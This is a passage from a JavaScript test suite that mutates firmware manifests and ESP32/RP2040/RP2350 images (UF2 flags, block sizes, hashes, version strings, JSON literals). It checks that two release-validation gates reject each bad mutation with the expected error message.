    write("manifest.json", Buffer.from(read("manifest.json").toString().replace('"new_install_improv_wait_time": 20', '"new_install_improv_wait_time": Infinity')));
  }, /\[json\] manifest\.json: Infinity is not valid JSON/, /\[json\] manifest\.json: Infinity is not valid JSON/],
  ["C16-I01c", "fw/manifest.json: a NaN literal (the checker used to read it with a plain json.load)", ({ read, write }) => {
    write("fw/manifest.json", Buffer.from(read("fw/manifest.json").toString().replace('"olostep_kill": false', '"olostep_kill": NaN')));
  }, /\[json\] \S*fw\/manifest\.json: NaN is not valid JSON/, /\[json\] fw\/manifest\.json: NaN is not valid JSON/],
];

/** C16's controls that must KEEP failing (they failed before round 8 and a new rule must not have loosened them). */
export const C16_KEPT = [
  ["C16-G01", "manifest.json gains allow_downgrade: true", ({ j, w }) => { const m = j(MAIN); m.allow_downgrade = true; w(MAIN, m); }, /manifest\.json must not carry allow_downgrade/, /manifest\.json carries allow_downgrade/],
  ["C16-G02", "manifest-hold.json: allow_downgrade is the string \"true\"", ({ j, w }) => { const m = j(HOLD); m.allow_downgrade = "true"; w(HOLD, m); }, /manifest-hold\.json must say allow_downgrade: true/, /manifest-hold\.json lost allow_downgrade/],
  ["C16-G05", "manifest-hold.json: version 0.3.3+r2 (build metadata) in the manifest and the build", ({ j, w }) => { const m = j(HOLD); m.version = "0.3.3+r2"; build(m, "ESP8266").version = "0.3.3+r2"; w(HOLD, m); }, /manifest-hold\.json says version='0\.3\.3\+r2'/, /manifest-hold\.json: version '0\.3\.3\+r2'/],
  ["C16-G08", "manifest-hold.json: the ESP8266 build twice", ({ j, w }) => { const m = j(HOLD); m.builds.push(clone(m.builds[0])); w(HOLD, m); }, /serves chip families \['ESP8266', 'ESP8266'\]/, /serves chip families \['ESP8266', 'ESP8266'\]/],
  ["C16-G09", "manifest.json + fry: the ESP32 parts' sha256 in UPPER case", ({ j, w }) => { for (const f of [MAIN, FRY]) { const m = j(f); for (const p of build(m, "ESP32").parts) p.sha256 = p.sha256.toUpperCase(); w(f, m); } }, /ESP32: fw\/bootloader-esp32\.bin sha256 is [0-9a-f]{64}, the web manifest claims [0-9A-F]{64}/, /ESP32: fw\/bootloader-esp32\.bin sha256 differs from the manifest/],
  ["C16-G10", "manifest.json + fry: a fifth part that writes boot_app0 again", ({ j, w }) => { for (const f of [MAIN, FRY]) { const m = j(f); const b = build(m, "ESP32"); b.parts.push(clone(b.parts[2])); w(f, m); } }, /ESP32: parts are .*a ESP32 build serves exactly/, /ESP32: parts are .*a ESP32 build serves exactly/],
  ["C16-H03", "manifest-fry.json: screen_presets for the ESP32-C3", ({ j, w }) => { const m = j(FRY); m.screen_presets["ESP32-C3"] = ["none"]; w(FRY, m); }, /screen_presets are/, /screen_presets are not the firmware's/],
  ["C16-I02", "manifest.json: a UTF-8 BOM at the start (the browser strips it, Python's utf-8 does not)", ({ read, write }) => { write("manifest.json", Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), read("manifest.json")])); }, /\[json\] manifest\.json: /, /\[json\] manifest\.json: /],
];

/** Harmless edits both gates must still accept (the controls that make the rows above count). */
export const C16_HARMLESS = [
  ["C16-A15", "manifest.json: the builds listed in another order", ({ j, w }) => { const m = j(MAIN); m.builds.reverse(); w(MAIN, m); }],
  ["C16-N01", "manifest.json: the same content with other whitespace", ({ read, write }) => { write("manifest.json", Buffer.from(JSON.stringify(JSON.parse(read("manifest.json").toString())) + "\n")); }],
  ["C16-N02", "a funding_url and a home_assistant_domain of the allowed shapes", ({ j, w }) => { const m = j(MAIN); m.funding_url = "https://example.org/fund?x=1"; m.home_assistant_domain = "fry_miner"; w(MAIN, m); }],
  ["C16-N03", "a full move to 0.4.37 (apps and Pico files re-versioned, everything re-hashed, the job's literal changed)", (s) => { moveTo(s, "0.4.37"); s.version = "0.4.37"; }],
];

/** Write `bytes` into a zero run inside UF2 payload blocks (skipping block 0 so RP2040 boot2 CRC stays intact). */
function uf2WithBytes(buf, bytes) {
  const blocks = uf2Blocks(buf);
  const needle = Buffer.from(bytes);
  const zero = Buffer.alloc(needle.length + 2);
  let placed = false;
  for (let i = 4; i < blocks.length; i++) {
    const pay = blocks[i].subarray(32, 32 + 256);
    const at = pay.indexOf(zero);
    if (at >= 0) {
      needle.copy(pay, at + 1);
      placed = true;
      break;
    }
  }
  assert.ok(placed, "no zero run in UF2 payload blocks");
  return uf2Join(blocks);
}

/** Repack a 256-byte-payload UF2 into 128-byte-payload blocks (same contiguous payload, different block size). */
function uf2Repack128(buf) {
  const out = [];
  for (const b of uf2Blocks(buf)) {
    const flags = b.readUInt32LE(8);
    const addr = b.readUInt32LE(12);
    const fam = b.readUInt32LE(28);
    for (const half of [0, 128]) {
      const nb = Buffer.alloc(512);
      [0x0a324655, 0x9e5d5157, flags, addr + half, 128, 0, 0, fam].forEach((v, i) => nb.writeUInt32LE(v, i * 4));
      b.subarray(32 + half, 32 + half + 128).copy(nb, 32);
      nb.writeUInt32LE(0x0ab16f30, 508);
      out.push(nb);
    }
  }
  return uf2Join(out);
}

/** Merge the four ESP32 parts at their offsets so only the app marker rule fails. */
function remergeEsp32Factory(s) {
  let image = Buffer.alloc(0);
  for (const [off, kind] of [[0x1000, "bootloader"], [0x8000, "partitions"], [0xe000, "boot_app0"], [0x10000, "firmware"]]) {
    const part = s.read(`fw/${kind}-esp32.bin`);
    if (image.length < off) image = Buffer.concat([image, Buffer.alloc(off - image.length, 0xff)]);
    image = Buffer.concat([image.subarray(0, off), part, image.subarray(off + part.length)]);
  }
  put(s, "fw/firmware-esp32-factory.bin", image);
}

/** Review C18 (round 9) + C17 NIT mutants: each must fail BOTH gates for its stated reason. */
export const C18_MUTANTS = [
  ["C18-G1a", "fw/firmware-esp32.bin carries the ota-test channel URL (sealed, factory re-merged, re-hashed everywhere)", (s) => {
    put(s, "fw/firmware-esp32.bin", withBytes(s.read("fw/firmware-esp32.bin"), "releases/download/ota-test/"));
    remergeEsp32Factory(s);
  }, /\[marker\] ESP32: fw\/firmware-esp32\.bin contains b'releases\/download\/ota-test\/', the ota-test channel URL/, /\[marker\] manifest\.json ESP32 fw\/firmware-esp32\.bin: contains 'releases\/download\/ota-test\/', the ota-test channel URL/],
  ["C18-G1u", "boards/fry-rp2040.uf2 carries the ota-test channel URL inside its payload (boot2 CRC intact, re-hashed)", (s) => {
    put(s, "boards/fry-rp2040.uf2", uf2WithBytes(s.read("boards/fry-rp2040.uf2"), "releases/download/ota-test/"));
  }, /\[uf2\] manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 its image contains b'releases\/download\/ota-test\/', the ota-test channel URL/, /\[marker\] manifest-fry\.json RP2040 boards\/fry-rp2040\.uf2: contains 'releases\/download\/ota-test\/', the ota-test channel URL/],
  ["C18-G2", "boards/fry-rp2040.uf2 has UF2_FLAG_NOT_MAIN_FLASH (0x0001) set on block 0 (re-hashed)", (s) => {
    const d = Buffer.from(s.read("boards/fry-rp2040.uf2"));
    d.writeUInt32LE(d.readUInt32LE(8) | 0x0001, 8);
    put(s, "boards/fry-rp2040.uf2", d);
  }, /manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 block 0 has UF2_FLAG_NOT_MAIN_FLASH \(0x0001\) set/, /manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 is not a UF2 with family id 0xe48bff56/],
  ["C18-G3", "boards/fry-rp2040.uf2 repacked with 128-byte payload blocks (contiguous payload intact, re-hashed)", (s) => {
    put(s, "boards/fry-rp2040.uf2", uf2Repack128(s.read("boards/fry-rp2040.uf2")));
  }, /manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 block 0 has payload size 128, expected 256/, /manifest-fry\.json RP2040: boards\/fry-rp2040\.uf2 is not a UF2 with family id 0xe48bff56/],
  ["C18-G4", "leading-zero version 0.04.3 moved consistently across manifests, apps, Pico files, and FLASHER_VERSION", (s) => {
    moveTo(s, "0.04.3"); s.version = "0.04.3";
  }, /\[version\] the version the flasher may serve is '0\.04\.3', it must be a plain X\.Y\.Z/, /\[version\] FLASHER_VERSION '0\.04\.3' is not a plain X\.Y\.Z/],
  ["C18-G7", "1-byte 0xE9 at fw/firmware-esp8266.bin referenced by both main manifests (fails both gates)", (s) => {
    s.write("fw/firmware-esp8266.bin", Buffer.from([0xe9]));
    for (const f of [MAIN, FRY]) {
      const m = s.j(f);
      const b = build(m, "ESP8266");
      b.parts[0].path = "fw/firmware-esp8266.bin";
      b.parts[0].sha256 = s.sha("fw/firmware-esp8266.bin");
      delete b.version;
      s.w(f, m);
    }
  }, /\[image\] ESP8266: fw\/firmware-esp8266\.bin is 1 bytes, too short/, /\[image\] manifest\.json ESP8266: fw\/firmware-esp8266\.bin is 1 bytes, too short/],
  ["C17-D5", "boards/fry-rp2350.uf2 has its IMAGE_DEF magic (d3 de ff ff) stripped from the first 4 KiB (re-hashed)", (s) => {
    const blocks = uf2Blocks(s.read("boards/fry-rp2350.uf2"));
    const magic = Buffer.from([0xd3, 0xde, 0xff, 0xff]);
    let stripped = 0;
    for (let i = 0; i < Math.min(16, blocks.length); i++) {
      const pay = blocks[i].subarray(32, 32 + 256);
      for (let at = pay.indexOf(magic); at >= 0; at = pay.indexOf(magic, at + 1)) {
        pay.fill(0, at, at + 4);
        stripped++;
      }
    }
    assert.ok(stripped >= 1, "no IMAGE_DEF magic found in first 4 KiB of RP2350 UF2");
    put(s, "boards/fry-rp2350.uf2", uf2Join(blocks));
  }, /\[uf2\] manifest-fry\.json RP2350: boards\/fry-rp2350\.uf2 has no IMAGE_DEF block in its first 4 KiB/, /\[uf2\] manifest-fry\.json RP2350: boards\/fry-rp2350\.uf2 has no IMAGE_DEF block in its first 4 KiB/],
];
